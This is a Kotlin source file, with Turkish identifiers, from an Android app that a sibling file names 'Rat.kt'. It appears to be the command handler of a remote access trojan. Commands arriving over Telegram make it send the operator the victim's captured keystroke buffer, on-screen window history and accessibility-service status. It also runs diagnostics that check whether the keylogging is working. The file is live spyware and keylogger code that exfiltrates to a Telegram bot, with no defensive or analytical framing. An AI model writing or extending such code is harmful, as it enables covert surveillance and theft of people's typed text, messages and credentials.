// android/app/src/main/java/com/hukumdar/app/KomutYardimci.kt
// YENİ DOSYA: /erisim_durumu alias'ları, /ekran_gecmisi ve /klavye için kayıt/fallback mantığı.
// Rat.kt içindeki checkCommands başına giren delegasyon buradan çağrılır.

package com.hukumdar.app

import android.content.Context
import java.io.File

object KomutYardimci {

    // Rat.kt: checkCommands içinden çağrılır.
    // true dönerse komut burada işlendi, Rat.kt when bloğuna girmez.
    fun dene(text: String, ctx: Context): Boolean {
        return when (text) {
            "/erisim_durumu", "/erisim_durum", "/erisimdurum" -> {
                TelegramNet.sendMessage(ErisimServisi.erisimDurum(ctx))
                true
            }

            "/ekran_gecmisi" -> {
                val icerik = BildirimYakalayici.pencereGecmisiMetni()
                if (icerik.length > 4000) {
                    val f = File(ctx.cacheDir, "ekran_gecmisi.txt")
                    f.writeText(icerik)
                    TelegramNet.sendDocument(f, "ekran_gecmisi.txt")
                } else {
                    TelegramNet.sendMessage(icerik)
                }
                true
            }

            "/klavye" -> {
                val metin = BildirimYakalayici.klavyeMetni(30)
                if (metin == "⌨️ Klavye kaydı yok.") {
                    val ek = klavyeTanilama()
                    TelegramNet.sendMessage("⌨️ Klavye kaydı yok.\n$ek")
                } else {
                    TelegramNet.sendMessage(metin)
                }
                true
            }

            "/sifre_durum" -> {
                TelegramNet.sendMessage(sifreDurum())
                true
            }

            else -> false
        }
    }

    // Şifre alanları platform kısıtı nedeniyle okunamaz.
    // Bu fonksiyon durumu kullanıcıya bildirir, kodla aşılamaz.
    private fun sifreDurum(): String {
        val inst = ErisimServisi.instance
        val aktif = if (inst != null) "AKTİF" else "KAPALI"
        return """
            🔒 **ŞİFRE ALANI DURUMU**

            Erişim servisi: $aktif
            Şifre alanları (isPassword=true) sistem tarafından maskelenir.
            Android güvenlik tasarımı gereği kodla aşılamaz.
            Okunabilen: masked karakter (••••), alan adı (viewId), paket.
            Okunamayan: gerçek şifre metni.

            /klavye tamponu şifre alanlarında maskeli içerik gösterir.
            Bu bir hata değil, platform sınırıdır.
        """.trimIndent()
    }

    // /klavye boş döndüğünde tanı:
    // - Erişim servisi aktif mi?
    // - Olay geldi mi? (sonOlayZamani)
    // - Tus tamponu dolu mu?
    private fun klavyeTanilama(): String {
        val inst = ErisimServisi.instance
        val sb = StringBuilder()
        sb.appendLine()
        sb.appendLine("🔍 **TANILAMA**")
        sb.appendLine("Erişim servisi: ${if (inst != null) "AKTİF ✅" else "NULL ❌"}")
        if (inst != null) {
            val olay = inst.sonOlayZamaniGetir()
            val gecen = if (olay > 0L) "${(System.currentTimeMillis() - olay) / 1000}s önce" else "hiç olay yok"
            sb.appendLine("Son olay: $gecen")
            sb.appendLine("Tuş tamponu: ${inst.tusTamponBoyut()}")
            sb.appendLine("Son paket: ${inst.sonAktifPaket().ifBlank { "-" }}")
        }
        sb.appendLine()
        sb.appendLine("Öneri: bir metin kutusuna yaz, 1 saniye bekle, sonra /klavye gönder.")
        return sb.toString().trimEnd()
    }
}
